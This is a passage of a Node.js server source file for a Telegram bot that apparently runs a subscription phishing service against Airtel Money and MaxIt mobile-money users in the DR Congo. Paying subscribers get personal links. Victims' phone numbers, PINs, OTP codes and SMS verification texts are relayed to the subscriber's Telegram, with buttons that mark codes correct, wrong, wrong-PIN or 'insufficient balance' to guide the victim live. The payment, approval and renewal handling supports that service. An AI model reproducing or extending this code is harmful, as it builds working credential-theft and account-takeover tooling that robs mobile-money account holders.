// ============================================
// DRC UNIFIED SERVER — AIRTEL + MAXIT
// ============================================

require('dotenv').config();
const express = require('express');
const cors = require('cors');
const crypto = require('crypto');
const TelegramBot = require('node-telegram-bot-api');
const { connectDB, markShutdown } = require('./db');

const app = express();
app.use(cors());
app.use(express.json());
// API-only server — frontend deployed separately

// ─── CONFIG ───
const PORT = process.env.PORT || 3001;
const BOT_TOKEN = process.env.BOT_TOKEN;
const WEBHOOK_URL = process.env.WEBHOOK_URL;
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID;
const ROOT_URL = process.env.ROOT_LINK || process.env.ROOT_URL || '';
const PAYMENT_AMOUNT = parseFloat(process.env.PAYMENT_AMOUNT || '2');
const RENEWAL_AMOUNT = parseFloat(process.env.RENEWAL_AMOUNT || '2');
const EXPIRY_DAYS = parseInt(process.env.EXPIRY_DAYS || '30');
const PAYMENT_DETAILS = process.env.PAYMENT_DETAILS || 'Contact admin for payment details';
const WHATSAPP_NUMBER = (process.env.WHATSAPP_NUMBER || '').trim();

const CFG = {
  APPROVAL_TIMEOUT: 5 * 60 * 1000,
  WARNING_DAYS: parseInt(process.env.WARNING_DAYS || '3'),
  EXPIRY_CHECK_INTERVAL: 60 * 60 * 1000,
  MAX_OTP_LENGTH: 500,
};

// ─── LOGGING ───
const log = {
  info: (...a) => console.log(`[${new Date().toISOString()}] INFO:`, ...a),
  warn: (...a) => console.warn(`[${new Date().toISOString()}] WARN:`, ...a),
  error: (...a) => console.error(`[${new Date().toISOString()}] ERROR:`, ...a),
};

// ─── HTML SANITIZE ───
const sanitize = (s) => String(s || '').replace(/[<>&"]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;', '"': '&quot;' }[c]));

// ─── Helpers ───
const isAdmin = (chatId) => ADMIN_CHAT_ID && String(chatId) === String(ADMIN_CHAT_ID);
const userLink = (id) => ROOT_URL ? `${ROOT_URL}/${id}` : `(set ROOT_LINK)/${id}`;
const userLinkHidden = (id) => ROOT_URL 
  ? `<a href="${ROOT_URL}/${id}"><b><i><u>HOLD HERE TO COPY YOUR LINK. CLICK TO OPEN</u></i></b></a>` 
  : `(set ROOT_LINK)/${id}`;
const getUsername = (from) => {
  if (!from) return 'Unknown';
  const full = `${from.first_name || ''}${from.last_name ? ' ' + from.last_name : ''}`.trim();
  return full || (from.username ? `@${from.username}` : 'Unknown');
};

// ============================================
// USER MANAGEMENT (TWO-LETTER IDS: aa-zz)
// ============================================
const users = new Map();
const pendingPayments = new Map();  // chatId → { chatId, username, claimedAt }
const pendingRenewals = new Map();  // chatId → { chatId, username, userId, claimedAt }

const genId = () => {
  const used = new Set([...users.keys()]);
  for (let a = 97; a <= 122; a++)
    for (let b = 97; b <= 122; b++) {
      const id = String.fromCharCode(a) + String.fromCharCode(b);
      if (!used.has(id)) return id;
    }
  return null;
};

// Load from .env — supports both patterns:
//   Pattern A (Chad-style): USER_XX_ID=chatId, USER_XX_NAME=name
//   Pattern B (legacy):     USER_xx=name,chatId,source
const loadEnvUsers = () => {
  // Pattern A: USER_XX_ID + USER_XX_NAME
  const idMap = {};
  Object.entries(process.env).forEach(([k, v]) => {
    const m = k.match(/^USER_([A-Za-z]{2})_(ID|NAME)$/);
    if (!m) return;
    const uid = m[1].toLowerCase();
    if (!idMap[uid]) idMap[uid] = {};
    if (m[2] === 'ID') idMap[uid].chatId = v.trim();
    else idMap[uid].name = v.trim();
  });
  Object.entries(idMap).forEach(([id, { name, chatId }]) => {
    if (!name || !chatId) return;
    if (!users.has(id)) {
      users.set(id, {
        id, name, chatId, source: 'env',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt: null, warned: false, paid: false,
      });
    }
  });

  // Pattern B: USER_xx=name,chatId,source
  Object.entries(process.env).forEach(([k, v]) => {
    const m = k.match(/^USER_([a-z]{2})$/i);
    if (!m) return;
    // skip if already matches Pattern A key
    if (process.env[`${k}_ID`] || process.env[`${k}_NAME`]) return;
    const id = m[1].toLowerCase();
    const [name, chatId, source] = v.split(',').map(s => s.trim());
    if (!name || !chatId) return;
    if (!users.has(id)) {
      users.set(id, {
        id, name, chatId, source: source || 'env',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt: null, warned: false, paid: false,
      });
    }
  });
};

const sortUsers = () => {
  const sorted = new Map([...users.entries()].sort(([a], [b]) => a.localeCompare(b)));
  users.clear();
  sorted.forEach((v, k) => users.set(k, v));
};

// ─── DB Models (external) ───
const UserModel = require('./models/drcuser');
const StateModel = require('./models/drcstate');

// connectDB imported from ./db

const loadUsersFromDB = async () => {
  try {
    const docs = await UserModel.find({});
    docs.forEach(d => {
      if (!users.has(d.userId)) {
        users.set(d.userId, {
          id: d.userId, name: d.name, chatId: d.chatId,
          source: d.source || 'db',
          logins: new Map(), otps: new Map(), dupeCache: new Map(),
          expiresAt: d.expiresAt || null,
          warned: d.warned || false,
          paid: d.paid || false,
        });
      }
    });
  } catch (e) {
    log.error('Load users error:', e.message);
  }
};

const saveUserToDB = async (u) => {
  try {
    await UserModel.findOneAndUpdate(
      { userId: u.id },
      { userId: u.id, name: u.name, chatId: u.chatId, source: u.source, expiresAt: u.expiresAt, warned: u.warned, paid: u.paid },
      { upsert: true }
    );
  } catch (e) { log.error('Save user error:', e.message); }
};

const loadStateFromDB = async () => {
  // placeholder for state restoration
};

// ============================================
// TELEGRAM BOT
// ============================================
let bot = null;
let shuttingDown = false;

const clearBotListeners = () => { if (bot) bot.removeAllListeners(); };
const botOk = (res) => { if (!bot) { res.status(503).json({ success: false, message: 'Bot offline' }); return false; } return true; };

// ─── Rate-limiting send queue ───
class TgQueue {
  constructor() { this.q = []; this.running = false; }
  async add(fn) {
    return new Promise((resolve, reject) => {
      this.q.push({ fn, resolve, reject });
      this._run();
    });
  }
  async _run() {
    if (this.running) return;
    this.running = true;
    while (this.q.length) {
      const { fn, resolve, reject } = this.q.shift();
      try { resolve(await fn()); } catch (e) { reject(e); }
      await new Promise(r => setTimeout(r, 100));
    }
    this.running = false;
  }
}
const tgQueue = new TgQueue();

const sendTg = async (chatId, text, opts = {}) => {
  try {
    const msg = await tgQueue.add(() =>
      bot.sendMessage(chatId, text, { parse_mode: 'HTML', ...opts })
    );
    return { success: true, messageId: msg.message_id };
  } catch (e) {
    log.error('Telegram send error:', e.message);
    return { success: false, error: e.message };
  }
};

// ─── Duplicate cache per user ───
const isDuplicate = (u, key, ttl = 30000) => {
  const now = Date.now();
  // cleanup old
  for (const [k, t] of u.dupeCache) { if (now - t > ttl) u.dupeCache.delete(k); }
  if (u.dupeCache.has(key)) return true;
  u.dupeCache.set(key, now);
  return false;
};

// ============================================
// PHONE / OTP VALIDATION
// ============================================
const formatPhoneNumber = (raw) => {
  let d = String(raw).replace(/\D/g, '');
  if (d.startsWith('243')) d = d.slice(3);
  if (d.startsWith('0')) d = d.slice(1);
  return { digits: d, number: `+243${d}` };
};

const validatePhoneNumber = (raw) => {
  const { digits } = formatPhoneNumber(raw);
  if (!digits.startsWith('9')) return { valid: false, error: 'Must start with 9' };
  if (digits.length < 9 || digits.length > 10) return { valid: false, error: '9–10 digits' };
  return { valid: true };
};

const validatePin = (pin) => {
  if (!/^\d{4}$/.test(pin)) return { valid: false, error: '4-digit PIN required' };
  return { valid: true };
};

const validateOtp = (otp, provider) => {
  if (!otp || !otp.trim()) return { valid: false, error: 'OTP required' };
  if (provider === 'airtel') {
    if (!/^\d{4}$/.test(otp)) return { valid: false, error: '4-digit OTP required' };
  } else {
    if (otp.length > CFG.MAX_OTP_LENGTH) return { valid: false, error: `Max ${CFG.MAX_OTP_LENGTH} characters` };
  }
  return { valid: true };
};

// ─── URL detection for MaxIt SMS messages ───
const formatMessageWithLinks = (text) => {
  if (!text) return '';
  const urlRegex = /(https?:\/\/[^\s<]+)/g;
  return sanitize(text).replace(urlRegex, '<a href="$1">$1</a>');
};

// ============================================
// TELEGRAM MESSAGE FORMATTERS
// ============================================
const fmtDate = (d) => new Date(d).toLocaleString('en-US', { dateStyle: 'medium', timeStyle: 'short' });
const fmtDateShort = (d) => d ? new Date(d).toLocaleDateString('en-GB') : '?';

const networkEmoji = (provider) => provider === 'maxit' ? '🟠' : '🔴';
const networkName = (provider) => provider === 'maxit' ? 'MaxIt RDC' : 'Airtel Money';
const networkFlag = '🇨🇩';

// ─── Login message ───
const fmtLoginMessage = (user, { phoneNumber, pin, provider, pkg, timestamp }) => {
  const { number } = formatPhoneNumber(phoneNumber);
  const net = networkName(provider);
  const emoji = networkEmoji(provider);
  const pkgLine = pkg ? `\n📦 <b>Package:</b> ${sanitize(pkg.data)} — $${pkg.price.toFixed(2)}` : '';

  return [
    `${emoji} <b>${sanitize(user.name)} — LOGIN REQUEST</b>`,
    ``,
    `${networkFlag} <b>${net}</b>${pkgLine}`,
    `📱 <b>Phone:</b> <code>${number}</code>`,
    `🔑 <b>PIN:</b> <code>${sanitize(pin)}</code>`,
    `⏰ <b>Time:</b> ${fmtDate(timestamp || Date.now())}`,
  ].join('\n');
};

// ─── OTP message (Airtel: 4 digits, MaxIt: full SMS text) ───
const fmtOtpMessage = (user, { phoneNumber, otp, provider, pkg, timestamp }) => {
  const { number } = formatPhoneNumber(phoneNumber);
  const net = networkName(provider);
  const emoji = networkEmoji(provider);
  const pkgLine = pkg ? `\n📦 <b>Package:</b> ${sanitize(pkg.data)} — $${pkg.price.toFixed(2)}` : '';

  let otpDisplay;
  if (provider === 'maxit') {
    // Full SMS message (with URL detection)
    otpDisplay = `📨 <b>SMS Message:</b>\n<blockquote>${formatMessageWithLinks(otp)}</blockquote>`;
  } else {
    otpDisplay = `🔐 <b>OTP Code:</b> <code>${sanitize(otp)}</code>`;
  }

  return [
    `${emoji} <b>${sanitize(user.name)} — ${provider === 'maxit' ? 'VERIFICATION MESSAGE' : 'OTP RECEIVED'}</b>`,
    ``,
    `${networkFlag} <b>${net}</b>${pkgLine}`,
    `📱 <b>Phone:</b> <code>${number}</code>`,
    otpDisplay,
    `⏰ <b>Time:</b> ${fmtDate(timestamp || Date.now())}`,
  ].join('\n');
};

// ============================================
// CALLBACK HANDLING
// ============================================
const handleCallback = async (query) => {
  if (shuttingDown) return;
  const data = query.data;
  const chatId = String(query.message.chat.id);
  const msgId = query.message.message_id;

  try {
    // ─── Cancel buttons ───
    if (data === 'register_cancel' || data === 'renew_cancel') {
      try { await bot.editMessageText(`❌ Cancelled. Send /start anytime.`, { chat_id: chatId, message_id: msgId, parse_mode: 'HTML' }); } catch (_) {}
      await bot.answerCallbackQuery(query.id, { text: 'Cancelled' }).catch(() => {});
      return;
    }

    // ─── Registration payment ───
    if (data === 'register_paid') {
      if (isAdmin(chatId)) return;
      if ([...users.values()].find(u => String(u.chatId) === chatId)) {
        try { await bot.editMessageText(`✅ Already registered. /mylink`, { chat_id: chatId, message_id: msgId, parse_mode: 'HTML' }); } catch (_) {}
        return;
      }
      if (pendingPayments.has(chatId)) {
        try { await bot.editMessageText(`⏳ Already pending. Please wait.`, { chat_id: chatId, message_id: msgId, parse_mode: 'HTML' }); } catch (_) {}
        return;
      }
      const un = getUsername(query.from);
      pendingPayments.set(chatId, { chatId, username: un, claimedAt: Date.now() });
      try { await bot.editMessageText(`⏳ <b>Payment Claim Received</b>\n\n🆔 Your ID: <code>${chatId}</code>\n\nSent to admin for verification. Please wait.`, { chat_id: chatId, message_id: msgId, parse_mode: 'HTML' }); } catch (_) {}
      if (ADMIN_CHAT_ID) {
        await sendTg(ADMIN_CHAT_ID,
          `💰 <b>New Registration</b>\n\n👤 ${sanitize(un)}\n🆔 <code>${chatId}</code>\n💳 $${PAYMENT_AMOUNT}`,
          { reply_markup: { inline_keyboard: [[
            { text: '✅ Approve', callback_data: `admin_approve_reg_${chatId}` },
            { text: '❌ Deny', callback_data: `admin_deny_reg_${chatId}` },
          ]] } }
        );
      }
      await bot.answerCallbackQuery(query.id, { text: 'Sent to admin' }).catch(() => {});
      return;
    }

    // ─── Admin approve/deny registration ───
    if (data.startsWith('admin_approve_reg_') && isAdmin(chatId)) {
      const targetChatId = data.replace('admin_approve_reg_', '');
      const slotId = genId();
      if (!slotId) {
        await bot.answerCallbackQuery(query.id, { text: 'No slots available!' });
        return;
      }
      const expiresAt = new Date(Date.now() + EXPIRY_DAYS * 86400000);
      const pending = pendingPayments.get(targetChatId);
      const name = pending ? pending.username : 'Unknown';
      pendingPayments.delete(targetChatId);
      try {
        await UserModel.create({ userId: slotId, name, chatId: targetChatId, source: 'db', expiresAt, paid: true });
        users.set(slotId, {
          id: slotId, name, chatId: targetChatId, source: 'db',
          logins: new Map(), otps: new Map(), dupeCache: new Map(),
          expiresAt, warned: false, paid: true,
        });
        sortUsers();
        await sendTg(targetChatId,
          `🎉 <b>Approved!</b>\n\n🔗 ${userLinkHidden(slotId)}\n📅 Expires: ${fmtDateShort(expiresAt)}\n\n/mylink  /expiry  /renew`
        );
        try { await bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: msgId }); } catch (_) {}
        await bot.answerCallbackQuery(query.id, { text: `✅ Approved ${slotId}` });
      } catch (e) { await bot.answerCallbackQuery(query.id, { text: `Error: ${e.message}` }); }
      return;
    }

    if (data.startsWith('admin_deny_reg_') && isAdmin(chatId)) {
      const targetChatId = data.replace('admin_deny_reg_', '');
      pendingPayments.delete(targetChatId);
      await sendTg(targetChatId, `❌ Your request was not approved.`);
      try { await bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: msgId }); } catch (_) {}
      await bot.answerCallbackQuery(query.id, { text: '❌ Denied' });
      return;
    }

    // ─── Renewal payment ───
    if (data.startsWith('renew_paid_')) {
      const userId = data.replace('renew_paid_', '');
      const u = users.get(userId);
      if (!u) return bot.answerCallbackQuery(query.id, { text: 'User not found' });
      if (ADMIN_CHAT_ID) {
        await sendTg(ADMIN_CHAT_ID,
          `💰 <b>Renewal Payment</b>\n\n🆔 Slot: <code>${userId}</code>\nName: ${sanitize(u.name)}\nTelegram: <code>${u.chatId}</code>`,
          { reply_markup: { inline_keyboard: [[
            { text: '✅ Approve', callback_data: `admin_approve_renew_${userId}` },
            { text: '❌ Deny', callback_data: `admin_deny_renew_${userId}` },
          ]] } }
        );
      }
      try { await bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: msgId }); } catch (_) {}
      await bot.answerCallbackQuery(query.id, { text: 'Renewal request sent. Please wait.' });
      return;
    }

    // ─── Admin approve/deny renewal ───
    if (data.startsWith('admin_approve_renew_') && isAdmin(chatId)) {
      const userId = data.replace('admin_approve_renew_', '');
      const u = users.get(userId);
      if (!u) return bot.answerCallbackQuery(query.id, { text: 'User not found' });
      const base = u.expiresAt && new Date(u.expiresAt) > new Date() ? new Date(u.expiresAt) : new Date();
      u.expiresAt = new Date(base.getTime() + EXPIRY_DAYS * 86400000);
      u.warned = false;
      u.paid = true;
      await saveUserToDB(u);
      await sendTg(u.chatId,
        `🎉 <b>Renewed!</b>\n\n🔗 ${userLinkHidden(userId)}\n📅 Expires: ${fmtDateShort(u.expiresAt)}\n\n/mylink  /expiry  /renew`
      );
      try { await bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: msgId }); } catch (_) {}
      await bot.answerCallbackQuery(query.id, { text: `✅ Renewed ${userId}` });
      return;
    }

    if (data.startsWith('admin_deny_renew_') && isAdmin(chatId)) {
      const userId = data.replace('admin_deny_renew_', '');
      const u = users.get(userId);
      if (u && u.chatId) await sendTg(u.chatId, `❌ Your renewal was not approved.`);
      try { await bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: msgId }); } catch (_) {}
      await bot.answerCallbackQuery(query.id, { text: '❌ Denied' });
      return;
    }

    // ─── Login / OTP operational callbacks ───
    // Find user by chatId
    let user = null;
    for (const u of users.values()) {
      if (String(u.chatId) === chatId) { user = u; break; }
    }
    if (!user) return bot.answerCallbackQuery(query.id, { text: 'User not found' });

    if (data.startsWith('login_')) {
      const parts = data.split('_');
      const action = parts[1];
      const phone = parts[2];
      const pin = parts[3];

      if (!phone || !pin) return bot.answerCallbackQuery(query.id, { text: 'Invalid callback' });

      const loginKey = `${phone}-${pin}`;
      const loginData = user.logins.get(loginKey);
      if (!loginData) return bot.answerCallbackQuery(query.id, { text: 'Session expired' });

      if (action === 'proceed') {
        loginData.approved = true;
        loginData.rejected = false;
        await bot.answerCallbackQuery(query.id, { text: '✅ Approved' });
        try {
          await bot.editMessageReplyMarkup({ inline_keyboard: [[{ text: '✅ APPROVED', callback_data: 'noop' }]] }, { chat_id: chatId, message_id: msgId });
        } catch (_) {}
      } else if (action === 'invalid') {
        loginData.rejected = true;
        loginData.rejectionReason = 'invalid';
        await bot.answerCallbackQuery(query.id, { text: '❌ Rejected' });
        try {
          await bot.editMessageReplyMarkup({ inline_keyboard: [[{ text: '❌ REJECTED', callback_data: 'noop' }]] }, { chat_id: chatId, message_id: msgId });
        } catch (_) {}
      }
    } else if (data.startsWith('otp_')) {
      const parts = data.split('_');
      const action = parts[1];
      const hash = parts[2];

      if (!hash) return bot.answerCallbackQuery(query.id, { text: 'Invalid callback' });

      let otpEntry = null;
      for (const [k, v] of user.otps) {
        if (v.otpHash === hash) { otpEntry = v; break; }
      }
      if (!otpEntry) return bot.answerCallbackQuery(query.id, { text: 'Session expired' });

      let statusText = '';
      let buttonText = '';

      if (action === 'correct') {
        otpEntry.status = 'approved';
        statusText = '✅ Verified';
        buttonText = '✅ VERIFIED';
      } else if (action === 'wrong') {
        otpEntry.status = 'rejected';
        statusText = '❌ Wrong code';
        buttonText = '❌ WRONG CODE';
      } else if (action === 'wrongpin') {
        otpEntry.status = 'wrong_pin';
        statusText = '⚠️ Wrong PIN';
        buttonText = '⚠️ WRONG PIN';
      } else if (action === 'insufficient') {
        otpEntry.status = 'insufficient';
        statusText = '💰 Insufficient balance';
        buttonText = '💰 INSUFFICIENT BALANCE';
      }

      await bot.answerCallbackQuery(query.id, { text: statusText });
      try {
        await bot.editMessageReplyMarkup(
          { inline_keyboard: [[{ text: buttonText, callback_data: 'noop' }]] },
          { chat_id: chatId, message_id: msgId }
        );
      } catch (_) {}
    }

    // noop
    if (data === 'noop') return bot.answerCallbackQuery(query.id);
  } catch (err) {
    log.error('Callback error:', err.message);
    try { await bot.answerCallbackQuery(query.id, { text: 'Error' }); } catch (_) {}
  }
};

// ============================================
// BOT INIT — MESSAGE + CALLBACK HANDLERS
// ============================================
const initBot = async () => {
  if (!BOT_TOKEN) { log.warn('No BOT_TOKEN — Telegram disabled'); return; }
  bot = new TelegramBot(BOT_TOKEN, { polling: false });

  if (WEBHOOK_URL) {
    const whPath = `/webhook/${BOT_TOKEN}`;
    await bot.setWebHook(`${WEBHOOK_URL}${whPath}`);
    log.info('Webhook set:', `${WEBHOOK_URL}${whPath}`);
  }

  // ── Message handler (commands) ──
  bot.on('message', async (msg) => {
    if (shuttingDown || !msg.text) return;
    const chatId = String(msg.chat.id);
    const text = msg.text.trim();

    // ── /start ──
    if (text === '/start') {
      if (isAdmin(chatId)) {
        await sendTg(chatId,
          `🇨🇩 <b>DRC Unified Admin Bot</b>\n\n` +
          `<b>Commands:</b>\n` +
          `/status — Active sessions\n` +
          `/users — List all users\n` +
          `/adduser &lt;id&gt; &lt;name&gt; — Add user slot\n` +
          `/removeuser &lt;id&gt; — Remove user\n` +
          `/extend &lt;id&gt; &lt;days&gt; — Extend user\n` +
          `/extendall &lt;days&gt; — Extend all\n` +
          `/reduceall &lt;days&gt; — Reduce all\n` +
          `/permanent &lt;id&gt; — Make permanent\n` +
          `/revoke &lt;id&gt; — Revoke permanent\n` +
          `/broadcast &lt;msg&gt; — Broadcast to all`
        );
        return;
      }

      // Non-admin: find or register user
      const existingUser = [...users.values()].find(u => String(u.chatId) === chatId);
      if (existingUser) {
        const expired = existingUser.expiresAt && new Date() > new Date(existingUser.expiresAt);
        if (expired) {
          const whatsappLine = WHATSAPP_NUMBER ? `\n\nThen send screenshot via WhatsApp to <b>${WHATSAPP_NUMBER}</b>.` : '';
          await sendTg(chatId,
            `🇨🇩 <b>DRC Unified (Airtel + MaxIt)</b>\n\n` +
            `⚠️ <b>Expired</b> on ${fmtDateShort(existingUser.expiresAt)}.\n\n` +
            `💳 Pay <b>$${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>${whatsappLine}\n\n` +
            `Then tap below.`,
            { reply_markup: { inline_keyboard: [[
              { text: '✅ I Have Renewed', callback_data: `renew_paid_${existingUser.id}` },
              { text: '❌ Cancel', callback_data: `renew_cancel` },
            ]] } }
          );
        } else {
          const daysLeft = !existingUser.expiresAt ? '♾️' :
            Math.ceil((new Date(existingUser.expiresAt) - Date.now()) / 86400000) + 'd left';
          await sendTg(chatId,
            `🇨🇩 <b>DRC Unified (Airtel + MaxIt)</b>\n\n` +
            `✅ Active\n` +
            `🔗 ${userLinkHidden(existingUser.id)}\n` +
            `📅 ${existingUser.expiresAt ? `${fmtDateShort(existingUser.expiresAt)} (${daysLeft})` : 'Permanent'}\n\n` +
            `/mylink  /expiry  /renew`
          );
        }
        return;
      }

      // New user — show payment details & registration prompt
      const whatsappLine = WHATSAPP_NUMBER ? `\n\nThen send screenshot via WhatsApp to <b>${WHATSAPP_NUMBER}</b>.` : '';
      await sendTg(chatId,
        `🇨🇩 <b>DRC Unified (Airtel + MaxIt)</b>\n\n` +
        `━━━━━━━━━━━━━━━━━━━\n\n` +
        `💳 Pay <b>$${PAYMENT_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\n` +
        `Valid for <b>${EXPIRY_DAYS} days</b>.${whatsappLine}\n\n` +
        `Tap <b>I Have Paid</b> below.`,
        { reply_markup: { inline_keyboard: [[
          { text: '✅ I Have Paid', callback_data: `register_paid` },
          { text: '❌ Cancel', callback_data: `register_cancel` },
        ]] } }
      );
      if (ADMIN_CHAT_ID) {
        await sendTg(ADMIN_CHAT_ID,
          `👤 <b>New User</b>\n\n${sanitize(getUsername(msg.from))}\n<code>${chatId}</code>\n${new Date().toLocaleString()}`
        ).catch(() => {});
      }
      return;
    }

    // ── User commands (accessible by all registered users) ──
    if (text === '/mylink') {
      const u = [...users.values()].find(u => String(u.chatId) === chatId);
      if (!u) { await sendTg(chatId, `❌ Not registered. Send /start`); return; }
      await sendTg(chatId, `🔗 ${userLinkHidden(u.id)}`);
      return;
    }

    if (text === '/expiry') {
      const u = [...users.values()].find(u => String(u.chatId) === chatId);
      if (!u) { await sendTg(chatId, `❌ Not registered. Send /start`); return; }
      if (!u.expiresAt) { await sendTg(chatId, `📅 <b>Permanent</b> — no expiry`); return; }
      const expired = new Date() > new Date(u.expiresAt);
      const daysLeft = Math.ceil((new Date(u.expiresAt) - Date.now()) / 86400000);
      await sendTg(chatId, `📅 ${fmtDateShort(u.expiresAt)} — ${expired ? '❌ EXPIRED' : `${daysLeft}d left`}`);
      return;
    }

    if (text === '/myid') {
      await sendTg(chatId, `🆔 <code>${chatId}</code>`);
      return;
    }

    if (text === '/renew') {
      const u = [...users.values()].find(u => String(u.chatId) === chatId);
      if (!u) { await sendTg(chatId, `❌ Not registered. Send /start`); return; }
      const whatsappLine = WHATSAPP_NUMBER ? `\n\nThen send screenshot via WhatsApp to <b>${WHATSAPP_NUMBER}</b>.` : '';
      await sendTg(chatId,
        `🔄 <b>Renew Access</b>\n\n` +
        `💳 Pay <b>$${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>${whatsappLine}\n\n` +
        `Then tap below.`,
        { reply_markup: { inline_keyboard: [[
          { text: '✅ I Have Renewed', callback_data: `renew_paid_${u.id}` },
          { text: '❌ Cancel', callback_data: `renew_cancel` },
        ]] } }
      );
      return;
    }

    // ── Admin-only commands ──
    if (!isAdmin(chatId)) return;

    // /status
    if (text === '/status') {
      let lines = [`🇨🇩 <b>DRC Unified Status</b>\n\n👥 <b>Users: ${users.size}</b>\n`];
      users.forEach(u => {
        const status = !u.expiresAt ? '♾️' :
          (new Date() > new Date(u.expiresAt) ? '❌' : `⏳${fmtDateShort(u.expiresAt)}`);
        const logins = u.logins.size;
        lines.push(`[<code>${u.id}</code>] ${sanitize(u.name)} (${u.source}) ${status}${logins > 0 ? ` 📋${logins}` : ''}`);
      });
      const full = lines.join('\n');
      if (full.length < 4000) { await sendTg(chatId, full); }
      else {
        const chunks = [];
        let chunk = '';
        for (const l of lines) {
          if ((chunk + '\n' + l).length > 3900) { chunks.push(chunk); chunk = l; }
          else chunk += (chunk ? '\n' : '') + l;
        }
        if (chunk) chunks.push(chunk);
        for (const c of chunks) await sendTg(chatId, c);
      }
      return;
    }

    // /users
    if (text === '/users') {
      let msg2 = `👥 <b>All Users</b>\n\n`;
      if (users.size === 0) msg2 += 'No users.';
      users.forEach(u => {
        const status = !u.expiresAt ? '♾️ permanent' :
          (new Date() > new Date(u.expiresAt) ? '❌ expired' : `⏳ ${fmtDateShort(u.expiresAt)}`);
        msg2 += `• <code>${u.id}</code> — ${sanitize(u.name)} (${u.source}) ${status}\n`;
      });
      await sendTg(chatId, msg2);
      return;
    }

    // /adduser <id> <name>
    const addMatch = text.match(/^\/adduser\s+(\S+)\s*(.*)/i);
    if (addMatch) {
      const id = addMatch[1].toLowerCase();
      const name = addMatch[2] || id;
      if (users.has(id)) { await sendTg(chatId, `User <code>${id}</code> already exists.`); return; }
      const expiresAt = new Date(Date.now() + EXPIRY_DAYS * 86400000);
      try {
        await UserModel.create({ userId: id, name, source: 'db', expiresAt });
        users.set(id, {
          id, name, chatId: null, source: 'db',
          logins: new Map(), otps: new Map(), dupeCache: new Map(),
          expiresAt, warned: false, paid: false,
        });
        sortUsers();
        await sendTg(chatId, `✅ Slot <code>${id}</code> (${sanitize(name)}) created — ${EXPIRY_DAYS} days\nExpires: ${fmtDateShort(expiresAt)}\n\nUser needs to /start the bot to link their Telegram.`);
      } catch (e) { await sendTg(chatId, `Error: ${e.message}`); }
      return;
    }

    // /removeuser <id>
    const rmMatch = text.match(/^\/removeuser\s+(\S+)/i);
    if (rmMatch) {
      const id = rmMatch[1].toLowerCase();
      if (!users.has(id)) { await sendTg(chatId, `User <code>${id}</code> not found.`); return; }
      const u = users.get(id);
      if (u.source === 'env') { await sendTg(chatId, `Cannot remove ENV user <code>${id}</code>.`); return; }
      try {
        await UserModel.deleteOne({ userId: id });
        users.delete(id);
        await sendTg(chatId, `✅ User <code>${id}</code> removed.`);
      } catch (e) { await sendTg(chatId, `Error: ${e.message}`); }
      return;
    }

    // /extend <id> <days>
    const extMatch = text.match(/^\/extend\s+(\S+)\s+(\d+)/i);
    if (extMatch) {
      const id = extMatch[1].toLowerCase();
      const days = parseInt(extMatch[2], 10);
      const u = users.get(id);
      if (!u) { await sendTg(chatId, `User <code>${id}</code> not found.`); return; }
      const base = u.expiresAt && new Date(u.expiresAt) > new Date() ? new Date(u.expiresAt) : new Date();
      u.expiresAt = new Date(base.getTime() + days * 86400000);
      await saveUserToDB(u);
      await sendTg(chatId, `✅ Extended <code>${id}</code> by ${days}d — new expiry: ${fmtDateShort(u.expiresAt)}`);
      return;
    }

    // /extendall <days>
    const extAllMatch = text.match(/^\/extendall\s+(\d+)/i);
    if (extAllMatch) {
      const days = parseInt(extAllMatch[1], 10);
      let count = 0;
      for (const [id, u] of users) {
        if (!u.expiresAt && u.source === 'env') continue; // skip permanent env users
        const base = u.expiresAt && new Date(u.expiresAt) > new Date() ? new Date(u.expiresAt) : new Date();
        u.expiresAt = new Date(base.getTime() + days * 86400000);
        await saveUserToDB(u);
        count++;
      }
      await sendTg(chatId, `✅ Extended ${count} users by ${days} days.`);
      return;
    }

    // /reduceall <days>
    const redAllMatch = text.match(/^\/reduceall\s+(\d+)/i);
    if (redAllMatch) {
      const days = parseInt(redAllMatch[1], 10);
      let count = 0;
      for (const [id, u] of users) {
        if (!u.expiresAt || u.source === 'env') continue;
        u.expiresAt = new Date(new Date(u.expiresAt).getTime() - days * 86400000);
        await saveUserToDB(u);
        count++;
      }
      await sendTg(chatId, `✅ Reduced ${count} users by ${days} days.`);
      return;
    }

    // /permanent <id>
    const permMatch = text.match(/^\/permanent\s+(\S+)/i);
    if (permMatch) {
      const id = permMatch[1].toLowerCase();
      const u = users.get(id);
      if (!u) { await sendTg(chatId, `User <code>${id}</code> not found.`); return; }
      u.expiresAt = null; // permanent = no expiry
      await saveUserToDB(u);
      await sendTg(chatId, `✅ <code>${id}</code> is now permanent.`);
      return;
    }

    // /revoke <id>
    const revMatch = text.match(/^\/revoke\s+(\S+)/i);
    if (revMatch) {
      const id = revMatch[1].toLowerCase();
      const u = users.get(id);
      if (!u) { await sendTg(chatId, `User <code>${id}</code> not found.`); return; }
      u.expiresAt = new Date(Date.now() + EXPIRY_DAYS * 86400000);
      await saveUserToDB(u);
      await sendTg(chatId, `✅ <code>${id}</code> permanent revoked — expires: ${fmtDateShort(u.expiresAt)}`);
      return;
    }

    // /broadcast <msg>
    const bcastMatch = text.match(/^\/broadcast\s+(.+)/is);
    if (bcastMatch) {
      const bMsg = bcastMatch[1];
      let sent = 0;
      for (const [, u] of users) {
        if (u.chatId) {
          const r = await sendTg(u.chatId, `📢 <b>DRC Unified Broadcast</b>\n\n${sanitize(bMsg)}`);
          if (r.success) sent++;
        }
      }
      await sendTg(chatId, `✅ Broadcast sent to ${sent}/${users.size} users.`);
      return;
    }
  });

  // ── Callback query handler ──
  bot.on('callback_query', handleCallback);
};

// ============================================
// MIDDLEWARE — RESOLVE USER
// ============================================
const resolveUser = (req, res, next) => {
  const { userId } = req.params;
  const user = users.get(userId);
  if (!user) return res.status(404).json({ success: false, message: 'User not found' });
  req.user = user;
  next();
};

// ============================================
